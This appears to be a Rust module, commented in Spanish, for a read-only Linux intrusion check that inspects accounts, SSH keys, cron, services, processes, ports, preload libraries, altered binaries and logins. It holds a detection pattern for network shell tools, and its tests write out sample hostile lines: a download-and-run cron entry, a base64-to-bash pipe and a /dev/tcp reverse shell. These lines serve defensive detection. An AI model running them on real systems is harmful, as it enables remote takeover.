//! `compromise_review`: «¿me han entrado?» en un solo informe.
//!
//! Lo que mira una persona de respuesta a incidentes en los primeros diez
//! minutos: cuentas, claves, cron, servicios, procesos, puertos,
//! `ld.so.preload`, binarios cambiados y últimos accesos. Solo lectura. Las
//! claves van por huella y comentario, nunca enteras.

#![cfg_attr(not(target_os = "linux"), allow(dead_code, unused_imports))]

use sb_agent_core::command_intake::CommandOutcome;
use serde::Serialize;
use std::time::Duration;

#[derive(Debug, Serialize, PartialEq, Eq, Clone, Copy, PartialOrd, Ord)]
#[serde(rename_all = "lowercase")]
pub enum Status {
    Ok,
    Warn,
    Bad,
}

#[derive(Debug, Serialize)]
pub struct Item {
    pub label: String,
    pub value: String,
    pub note: Option<String>,
}

#[derive(Debug, Serialize)]
pub struct Section {
    pub id: &'static str,
    pub title: &'static str,
    pub status: Status,
    pub items: Vec<Item>,
}

/// Tope de elementos por sección para que el informe no se dispare.
const MAX_ITEMS: usize = 100;

fn item(label: impl Into<String>, value: impl Into<String>, note: Option<String>) -> Item {
    Item {
        label: label.into(),
        value: value.into(),
        note,
    }
}

fn section(id: &'static str, title: &'static str, status: Status, mut items: Vec<Item>) -> Section {
    if items.len() > MAX_ITEMS {
        let extra = items.len() - MAX_ITEMS;
        items.truncate(MAX_ITEMS);
        items.push(item("…", format!("{extra} más"), None));
    }
    Section {
        id,
        title,
        status,
        items,
    }
}

pub async fn handle() -> CommandOutcome {
    #[cfg(target_os = "linux")]
    {
        tokio::task::spawn_blocking(|| {
            let report = serde_json::json!({
                "generated_at": super::sys::now_iso(),
                "sections": build_report(),
            });
            CommandOutcome::ok(report.to_string())
        })
        .await
        .unwrap_or_else(|e| CommandOutcome::failed(format!("task panicked: {e}")))
    }
    #[cfg(not(target_os = "linux"))]
    {
        CommandOutcome::failed("La revisión de compromiso solo funciona en Linux.".to_string())
    }
}

#[cfg(target_os = "linux")]
fn build_report() -> Vec<Section> {
    vec![
        users_section(),
        keys_section(),
        cron_section(),
        services_section(),
        processes_section(),
        listening_section(),
        preload_section(),
        binaries_section(),
        logins_section(),
    ]
}

// ─── Usuarios ───

#[cfg(target_os = "linux")]
fn users_section() -> Section {
    use crate::modules::accounts;
    let users = accounts::read_passwd();
    let shadow = std::fs::read_to_string("/etc/shadow").unwrap_or_default();
    let empty_pw = empty_password_users(&shadow);
    let privileged = accounts::privileged_users();
    let mut status = Status::Ok;
    let mut items = Vec::new();
    for u in &users {
        let uid0 = u.uid == 0 && u.name != "root";
        let login = accounts::has_login_shell(&u.shell);
        if !login && !uid0 {
            continue;
        }
        let mut notes = Vec::new();
        if uid0 {
            status = Status::Bad;
            notes.push("UID 0 sin ser root: es root con otro nombre".to_string());
        }
        if empty_pw.contains(&u.name) {
            status = Status::Bad;
            notes.push("sin contraseña".to_string());
        }
        if privileged.contains(&u.name) {
            notes.push("puede ser root (sudo/docker)".to_string());
        }
        items.push(item(
            &u.name,
            format!("UID {} · {}", u.uid, u.shell),
            (!notes.is_empty()).then(|| notes.join("; ")),
        ));
    }
    section("users", "Usuarios con shell y UID 0", status, items)
}

/// Usuarios con el campo de contraseña vacío en `/etc/shadow` (entran sin
/// contraseña donde PAM lo permita). Nunca se mira ni se devuelve el hash.
pub fn empty_password_users(shadow: &str) -> Vec<String> {
    shadow
        .lines()
        .filter_map(|l| {
            let mut f = l.split(':');
            let name = f.next()?;
            f.next()?.is_empty().then(|| name.to_string())
        })
        .collect()
}

// ─── Claves SSH ───

#[cfg(target_os = "linux")]
fn keys_section() -> Section {
    use crate::modules::{accounts, sshkeys};
    let mut status = Status::Ok;
    let mut items = Vec::new();
    let mut seen_homes = std::collections::HashSet::new();
    for u in accounts::read_passwd() {
        if u.home.is_empty() || u.home == "/" || !seen_homes.insert(u.home.clone()) {
            continue;
        }
        for name in ["authorized_keys", "authorized_keys2"] {
            let path = std::path::Path::new(&u.home).join(".ssh").join(name);
            let Ok(content) = std::fs::read_to_string(&path) else {
                continue;
            };
            let days = days_since_modified(&path);
            let recent = days.is_some_and(|d| d < 7);
            if recent {
                status = status.max(Status::Warn);
            }
            for k in sshkeys::parse_authorized_keys(&content) {
                let mut note = if k.comment.is_empty() {
                    "sin comentario".to_string()
                } else {
                    k.comment.clone()
                };
                if recent {
                    note.push_str(&format!(
                        " · {} cambiado hace {} día(s)",
                        name,
                        days.unwrap_or(0)
                    ));
                }
                items.push(item(&u.name, k.fingerprint, Some(note)));
            }
        }
    }
    section("authorized_keys", "Claves SSH autorizadas", status, items)
}

#[cfg(target_os = "linux")]
fn days_since_modified(path: &std::path::Path) -> Option<u64> {
    let m = std::fs::metadata(path).ok()?.modified().ok()?;
    Some(m.elapsed().ok()?.as_secs() / 86_400)
}

// ─── Cron y timers ───

/// Una línea de cron o una orden que huele a intrusión.
pub fn suspicious_command(line: &str) -> bool {
    let l = line.to_lowercase();
    let downloads_and_runs = (l.contains("curl ") || l.contains("wget "))
        && (l.contains("| sh") || l.contains("|sh") || l.contains("| bash") || l.contains("|bash"));
    downloads_and_runs
        || l.contains("/tmp/")
        || l.contains("/dev/shm")
        || l.contains("/var/tmp/")
        || l.contains("base64 -d")
        || l.contains("base64 --decode")
        || l.contains("/dev/tcp/")
        || l.contains(" nc ")
        || l.contains("ncat ")
}

#[cfg(target_os = "linux")]
fn cron_section() -> Section {
    let mut files: Vec<std::path::PathBuf> = vec!["/etc/crontab".into()];
    for dir in ["/etc/cron.d", "/var/spool/cron/crontabs", "/var/spool/cron"] {
        if let Ok(entries) = std::fs::read_dir(dir) {
            let mut v: Vec<_> = entries
                .flatten()
                .map(|e| e.path())
                .filter(|p| p.is_file())
                .collect();
            v.sort();
            files.extend(v);
        }
    }
    let mut status = Status::Ok;
    let mut items = Vec::new();
    for f in files {
        let Ok(content) = std::fs::read_to_string(&f) else {
            continue;
        };
        for line in content.lines() {
            let t = line.trim();
            if t.is_empty() || t.starts_with('#') || is_env_assignment(t) {
                continue;
            }
            let bad = suspicious_command(t);
            if bad {
                status = Status::Bad;
            }
            items.push(item(
                f.to_string_lossy(),
                t.chars().take(300).collect::<String>(),
                bad.then(|| {
                    "ejecuta desde un directorio temporal o descarga y ejecuta".to_string()
                }),
            ));
        }
    }
    if let Some(r) = super::sys::run(
        "systemctl",
        &["list-timers", "--all", "--no-legend", "--no-pager"],
        Duration::from_secs(15),
    ) {
        for line in r.stdout.lines() {
            // La unidad que activa es la última columna.
            let cols: Vec<&str> = line.split_whitespace().collect();
            if let Some(activates) = cols.last() {
                let timer = cols.iter().rev().nth(1).copied().unwrap_or_default();
                items.push(item("timer", format!("{timer} → {activates}"), None));
            }
        }
    }
    section("cron", "Cron y temporizadores", status, items)
}

fn is_env_assignment(t: &str) -> bool {
    let Some((k, _)) = t.split_once('=') else {
        return false;
    };
    !k.is_empty() && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

// ─── Servicios ───

#[cfg(target_os = "linux")]
fn services_section() -> Section {
    let mut units: Vec<std::path::PathBuf> = std::fs::read_dir("/etc/systemd/system")
        .map(|e| {
            e.flatten()
                .map(|e| e.path())
                .filter(|p| {
                    p.extension().is_some_and(|x| x == "service")
                        && p.symlink_metadata().is_ok_and(|m| m.is_file())
                })
                .collect()
        })
        .unwrap_or_default();
    units.sort();
    let owned = package_owned(&units);
    let mut status = Status::Ok;
    let mut items = Vec::new();
    for u in units.iter().filter(|u| !owned.contains(*u)) {
        let content = std::fs::read_to_string(u).unwrap_or_default();
        let exec = content
            .lines()
            .find_map(|l| l.trim().strip_prefix("ExecStart="))
            .unwrap_or("")
            .trim_start_matches(['-', '@', '+', '!', ':'])
            .to_string();
        let bad = suspicious_command(&exec) || exec_hidden_path(&exec);
        if bad {
            status = Status::Bad;
        }
        items.push(item(
            u.file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_default(),
            exec.chars().take(300).collect::<String>(),
            Some(if bad {
                "arranca desde un sitio temporal u oculto".to_string()
            } else {
                "no es de ningún paquete: comprueba que lo instalaste tú".to_string()
            }),
        ));
    }
    section("services", "Servicios que no son de paquete", status, items)
}

/// Binario en una carpeta oculta (`/root/.x/miner`).
pub fn exec_hidden_path(exec: &str) -> bool {
    exec.split_whitespace().next().is_some_and(|bin| {
        bin.split('/')
            .any(|seg| seg.starts_with('.') && seg.len() > 1 && seg != "..")
    })
}

/// Qué ficheros son de algún paquete (dpkg o rpm). Si no hay gestor, todos
/// cuentan como «no de paquete».
#[cfg(target_os = "linux")]
fn package_owned(paths: &[std::path::PathBuf]) -> std::collections::HashSet<std::path::PathBuf> {
    let mut owned = std::collections::HashSet::new();
    if paths.is_empty() {
        return owned;
    }
    let args: Vec<String> = paths
        .iter()
        .map(|p| p.to_string_lossy().to_string())
        .collect();
    let refs: Vec<&str> = args.iter().map(String::as_str).collect();
    if super::sys::which("dpkg") {
        let mut a = vec!["-S"];
        a.extend(&refs);
        if let Some(r) = super::sys::run("dpkg", &a, Duration::from_secs(30)) {
            for line in r.stdout.lines() {
                if let Some((_, path)) = line.split_once(": ") {
                    owned.insert(std::path::PathBuf::from(path.trim()));
                }
            }
        }
    } else if super::sys::which("rpm") {
        for p in paths {
            if super::sys::run(
                "rpm",
                &["-qf", &p.to_string_lossy()],
                Duration::from_secs(10),
            )
            .is_some_and(|r| r.success)
            {
                owned.insert(p.clone());
            }
        }
    }
    owned
}

// ─── Procesos ───

/// Estado de un ejecutable de proceso: desde temporal (malo), borrado
/// (aviso) o normal.
pub fn classify_exe(exe: &str) -> Option<(Status, &'static str)> {
    let temp = ["/tmp/", "/var/tmp/", "/dev/shm/"]
        .iter()
        .any(|d| exe.starts_with(d));
    if temp {
        Some((Status::Bad, "se ejecuta desde un directorio temporal"))
    } else if exe.ends_with(" (deleted)") {
        Some((
            Status::Warn,
            "su binario está borrado: actualizado sin reiniciar o algo que se esconde",
        ))
    } else {
        None
    }
}

#[cfg(target_os = "linux")]
fn processes_section() -> Section {
    let mut status = Status::Ok;
    let mut items = Vec::new();
    for (pid, exe) in proc_exes() {
        let Some((st, note)) = classify_exe(&exe) else {
            continue;
        };
        status = status.max(st);
        let comm = std::fs::read_to_string(format!("/proc/{pid}/comm"))
            .map(|c| c.trim().to_string())
            .unwrap_or_default();
        items.push(item(
            format!("{comm} (PID {pid})"),
            exe,
            Some(note.to_string()),
        ));
    }
    section(
        "processes",
        "Procesos desde /tmp, /dev/shm o borrados",
        status,
        items,
    )
}

#[cfg(target_os = "linux")]
pub fn proc_exes() -> Vec<(u32, String)> {
    let mut out = Vec::new();
    if let Ok(entries) = std::fs::read_dir("/proc") {
        for e in entries.flatten() {
            let Some(pid) = e.file_name().to_str().and_then(|s| s.parse::<u32>().ok()) else {
                continue;
            };
            if let Ok(exe) = std::fs::read_link(e.path().join("exe")) {
                out.push((pid, exe.to_string_lossy().to_string()));
            }
        }
    }
    out.sort();
    out
}

// ─── Puertos ───

#[cfg(target_os = "linux")]
fn listening_section() -> Section {
    use crate::modules::procnet;
    let owners = procnet::socket_owners();
    let ssh_port = crate::modules::ssh_auditor::detect_ssh_port();
    let mut status = Status::Ok;
    let mut items = Vec::new();
    let mut seen = std::collections::BTreeSet::new();
    for s in procnet::listening() {
        if !seen.insert((s.local, s.local_port)) {
            continue;
        }
        let exposed = !s.local.is_loopback();
        let usual = matches!(s.local_port, 80 | 443) || s.local_port == ssh_port;
        if exposed && !usual {
            status = status.max(Status::Warn);
        }
        let owner = owners
            .get(&s.inode)
            .map(|o| format!("{} (PID {})", o.comm, o.pid));
        let note = match (exposed && !usual, owner) {
            (true, Some(o)) => Some(format!("{o} · abierto fuera de localhost")),
            (true, None) => Some("abierto fuera de localhost".to_string()),
            (false, o) => o,
        };
        items.push(item(
            format!("tcp/{}", s.local_port),
            s.local.to_string(),
            note,
        ));
    }
    section("listening", "Puertos en escucha", status, items)
}

// ─── ld.so.preload ───

#[cfg(target_os = "linux")]
fn preload_section() -> Section {
    let content = std::fs::read_to_string("/etc/ld.so.preload").unwrap_or_default();
    let libs: Vec<&str> = content
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    let items = libs
        .iter()
        .map(|l| {
            item(
                "/etc/ld.so.preload",
                *l,
                Some("se carga en todos los procesos: así se esconden los rootkits".to_string()),
            )
        })
        .collect::<Vec<_>>();
    section(
        "ld_preload",
        "ld.so.preload",
        if items.is_empty() {
            Status::Ok
        } else {
            Status::Bad
        },
        items,
    )
}

// ─── Binarios del sistema ───

const SYSTEM_BIN_DIRS: &[&str] = &["/usr/bin/", "/usr/sbin/", "/bin/", "/sbin/"];

/// Ficheros de `dpkg --verify` o `rpm -Va` con el resumen cambiado (la
/// tercera marca es `5`) dentro de los directorios de binarios del sistema.
pub fn changed_system_binaries(verify_output: &str) -> Vec<String> {
    verify_output
        .lines()
        .filter_map(|l| {
            let flags = l.split_whitespace().next()?;
            let path = l.split_whitespace().last()?;
            (flags.len() >= 9
                && flags.as_bytes()[2] == b'5'
                && SYSTEM_BIN_DIRS.iter().any(|d| path.starts_with(d)))
            .then(|| path.to_string())
        })
        .collect()
}

#[cfg(target_os = "linux")]
fn binaries_section() -> Section {
    let timeout = Duration::from_secs(150);
    let out = if super::sys::which("dpkg") {
        super::sys::run("dpkg", &["--verify"], timeout)
    } else if super::sys::which("rpm") {
        super::sys::run(
            "rpm",
            &["-Va", "--nomtime", "--nouser", "--nogroup", "--nomode"],
            timeout,
        )
    } else {
        None
    };
    let Some(out) = out else {
        return section(
            "system_binaries",
            "Binarios del sistema cambiados",
            Status::Warn,
            vec![item(
                "comprobación",
                "no hecha",
                Some("no hay dpkg ni rpm, o no acabó a tiempo".to_string()),
            )],
        );
    };
    let changed = changed_system_binaries(&out.stdout);
    let items = changed
        .iter()
        .map(|p| {
            item(
                p,
                "cambiado",
                Some("no coincide con el paquete instalado".to_string()),
            )
        })
        .collect::<Vec<_>>();
    section(
        "system_binaries",
        "Binarios del sistema cambiados",
        if items.is_empty() {
            Status::Ok
        } else {
            Status::Bad
        },
        items,
    )
}

// ─── Últimos accesos ───

#[derive(Debug, PartialEq)]
pub struct Access {
    pub when: String,
    pub user: String,
    pub ip: String,
    pub method: String,
}

/// Accesos aceptados de un trozo de `auth.log` (`Accepted <método> for …`).
pub fn parse_accesses(lines: &[String]) -> Vec<Access> {
    lines
        .iter()
        .filter_map(|line| {
            let idx = line.find("Accepted ")?;
            let mut w = line[idx + "Accepted ".len()..].split_whitespace();
            let method = w.next()?;
            (w.next()? == "for").then_some(())?;
            let user = w.next()?;
            (w.next()? == "from").then_some(())?;
            let ip = w.next()?;
            // Fecha: primer campo (ISO) o los tres primeros (syslog clásico).
            let first = line.split_whitespace().next().unwrap_or_default();
            let when = if first.contains('T') {
                first.to_string()
            } else {
                line.split_whitespace()
                    .take(3)
                    .collect::<Vec<_>>()
                    .join(" ")
            };
            Some(Access {
                when,
                user: user.to_string(),
                ip: ip.to_string(),
                method: method.to_string(),
            })
        })
        .collect()
}

#[cfg(target_os = "linux")]
fn logins_section() -> Section {
    let tail = super::sys::tail_lines("/var/log/auth.log", 20_000, 4 << 20, 500);
    let accesses = parse_accesses(&tail);
    let known = std::fs::read_to_string(format!("{}/known_logins.json", super::sys::STATE_DIR))
        .ok()
        .and_then(|c| serde_json::from_str::<std::collections::BTreeSet<String>>(&c).ok());
    let mut status = Status::Ok;
    let mut items = Vec::new();
    // Un acceso por usuario e IP, el último.
    let mut seen = std::collections::HashSet::new();
    for a in accesses.iter().rev() {
        if !seen.insert((a.user.clone(), a.ip.clone(), a.method.clone())) {
            continue;
        }
        let mut notes = Vec::new();
        if a.method == "password" {
            status = status.max(Status::Warn);
            notes.push("con contraseña".to_string());
        }
        // Si no está en los accesos conocidos aún, es de los últimos 10 s.
        if known
            .as_ref()
            .is_some_and(|k| !k.contains(&format!("{}@{}", a.user, a.ip)))
        {
            status = status.max(Status::Warn);
            notes.push("IP nueva".to_string());
        }
        items.push(item(
            format!("{} desde {}", a.user, a.ip),
            format!("{} · {}", a.when, a.method),
            (!notes.is_empty()).then(|| notes.join("; ")),
        ));
    }
    // Consola física o serie: alguien con acceso al panel del proveedor.
    if let Some(r) = super::sys::run("last", &["-i", "-w", "-n", "50"], Duration::from_secs(10)) {
        for line in r.stdout.lines() {
            let tty = line.split_whitespace().nth(1).unwrap_or_default();
            if tty.starts_with("tty") || tty.starts_with("ttyS") || tty == "console" {
                status = status.max(Status::Warn);
                items.push(item(
                    "consola",
                    line.split_whitespace().collect::<Vec<_>>().join(" "),
                    Some("entrada por consola: solo con acceso al panel del proveedor".to_string()),
                ));
            }
        }
    }
    if items.is_empty() {
        items.push(item(
            "auth.log",
            "sin accesos",
            Some("no hay /var/log/auth.log o no tiene accesos recientes".to_string()),
        ));
    }
    section("logins", "Últimos accesos", status, items)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn contrasenas_vacias_sin_mirar_hashes() {
        let shadow = "root:$y$j9T$abc:19000:0:99999:7:::\nmalo::19000::::::\nbloq:!:19000::::::\n";
        assert_eq!(empty_password_users(shadow), vec!["malo"]);
    }

    #[test]
    fn ordenes_sospechosas() {
        assert!(suspicious_command(
            "* * * * * root curl -fsSL http://x/y.sh | sh"
        ));
        assert!(suspicious_command("@reboot /tmp/.x/kdevtmpfsi"));
        assert!(suspicious_command(
            "*/5 * * * * echo aGk= | base64 -d | bash"
        ));
        assert!(suspicious_command("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"));
        assert!(!suspicious_command(
            "17 * * * * root cd / && run-parts --report /etc/cron.hourly"
        ));
        assert!(is_env_assignment("SHELL=/bin/sh"));
        assert!(!is_env_assignment("0 3 * * * root /usr/bin/x --a=b"));
    }

    #[test]
    fn rutas_ocultas_y_procesos() {
        assert!(exec_hidden_path("/root/.cache/.x/miner --pool"));
        assert!(!exec_hidden_path("/usr/local/bin/app serve"));
        assert_eq!(classify_exe("/tmp/x").map(|c| c.0), Some(Status::Bad));
        assert_eq!(classify_exe("/dev/shm/a").map(|c| c.0), Some(Status::Bad));
        assert_eq!(
            classify_exe("/usr/sbin/nginx (deleted)").map(|c| c.0),
            Some(Status::Warn)
        );
        assert_eq!(classify_exe("/usr/bin/bash"), None);
    }

    #[test]
    fn verificacion_de_paquetes() {
        let dpkg = "??5??????   /usr/bin/ls\n??5?????? c /etc/ssh/sshd_config\n?????????   /usr/sbin/sshd\n??5??????   /usr/share/doc/x\n";
        assert_eq!(changed_system_binaries(dpkg), vec!["/usr/bin/ls"]);
        let rpm =
            "S.5....T.    /usr/sbin/sshd\n.M.......  c /etc/sudoers\nmissing     /usr/bin/x\n";
        assert_eq!(changed_system_binaries(rpm), vec!["/usr/sbin/sshd"]);
    }

    #[test]
    fn accesos() {
        let lines = vec![
            "2026-12-17T10:00:00.1+00:00 srv sshd[1]: Accepted publickey for root from 1.2.3.4 port 5 ssh2: ED25519 SHA256:x".to_string(),
            "Dec 17 10:01:00 srv sshd[2]: Accepted password for ana from 5.6.7.8 port 6 ssh2".to_string(),
            "Dec 17 10:02:00 srv sshd[3]: Failed password for root from 9.9.9.9 port 7 ssh2".to_string(),
        ];
        let a = parse_accesses(&lines);
        assert_eq!(a.len(), 2);
        assert_eq!(a[0].when, "2026-12-17T10:00:00.1+00:00");
        assert_eq!(a[1].when, "Dec 17 10:01:00");
        assert_eq!(a[1].method, "password");
    }

    #[test]
    fn secciones_recortadas_y_json() {
        let items = (0..150).map(|i| item(i.to_string(), "v", None)).collect();
        let s = section("x", "X", Status::Warn, items);
        assert_eq!(s.items.len(), MAX_ITEMS + 1);
        let j = serde_json::to_value(&s).unwrap();
        assert_eq!(j["status"], "warn");
        assert!(j["items"][0]["note"].is_null());
    }
}
